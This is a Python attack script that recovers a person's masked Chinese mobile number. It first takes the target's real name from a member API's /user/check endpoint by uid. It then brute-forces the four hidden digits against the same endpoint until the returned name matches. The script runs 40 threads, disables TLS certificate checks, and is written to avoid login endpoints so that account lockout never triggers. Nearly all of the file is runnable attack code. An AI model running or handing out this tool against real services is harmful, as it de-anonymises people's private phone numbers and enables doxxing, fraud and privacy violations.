#!/usr/bin/env python3
"""Recover a masked CN mobile (AAA****BBBB) via a member-API mobile->realname oracle.

The member APIs in this family expose POST /user/check:
    {"uid": "<id>"}      -> {"data": {"realname": "..."}}
    {"mobile": "<11d>"}  -> {"data": {"realname": "..."}}

Given uid + masked phone, resolve the real name from uid, then brute the four
hidden digits and stop on the first mobile whose realname matches. Does not
touch login, so it triggers no account lockout.

Usage:
  phone_oracle_brute.py --api https://lzapi.example.cc/api --token <JWT> \
      --uid 141305 --masked '166****8687' [--threads 40] [--version 1.1.2]
"""
import argparse
import json
import queue
import ssl
import sys
import threading
import urllib.request

_CTX = ssl.create_default_context()
_CTX.check_hostname = False
_CTX.verify_mode = ssl.CERT_NONE


def _post(api, body, token, version, timeout=10):
    req = urllib.request.Request(
        api.rstrip("/") + "/user/check",
        data=json.dumps(body).encode(),
        headers={
            "Accept": "application/json",
            "Content-Type": "application/json",
            "X-App-Version": version,
            "Authorization": token,
        },
        method="POST",
    )
    try:
        return json.loads(urllib.request.urlopen(req, timeout=timeout, context=_CTX).read().decode())
    except Exception:
        return {}


def realname(api, token, version, uid):
    data = _post(api, {"uid": uid}, token, version).get("data") or {}
    return (data.get("realname") or "").strip()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--api", required=True, help="e.g. https://host/api")
    ap.add_argument("--token", required=True, help="member JWT (Authorization header)")
    ap.add_argument("--uid", required=True)
    ap.add_argument("--masked", required=True, help="AAA****BBBB")
    ap.add_argument("--threads", type=int, default=40)
    ap.add_argument("--version", default="1.1.2")
    args = ap.parse_args()

    if "****" not in args.masked:
        sys.exit("masked must look like 166****8687")
    pre, suf = args.masked.split("****", 1)
    rn = realname(args.api, args.token, args.version, args.uid)
    if not rn:
        sys.exit("uid has no realname in the member DB; oracle cannot match (use the member realName, not the IM nickname)")
    print(f"realname={rn} prefix={pre} suffix={suf}", flush=True)

    q = queue.Queue()
    for i in range(10000):
        q.put(f"{pre}{i:04d}{suf}")
    found = []

    def work():
        while not found:
            try:
                mobile = q.get_nowait()
            except queue.Empty:
                return
            d = _post(args.api, {"mobile": mobile}, args.token, args.version)
            if rn in json.dumps(d, ensure_ascii=False):
                found.append(mobile)
                print(f"HIT {mobile}", flush=True)
                return

    threads = [threading.Thread(target=work, daemon=True) for _ in range(args.threads)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    if not found:
        print("NO HIT (mask format changed or name mismatch; verify with the uid realname)", flush=True)


if __name__ == "__main__":
    main()
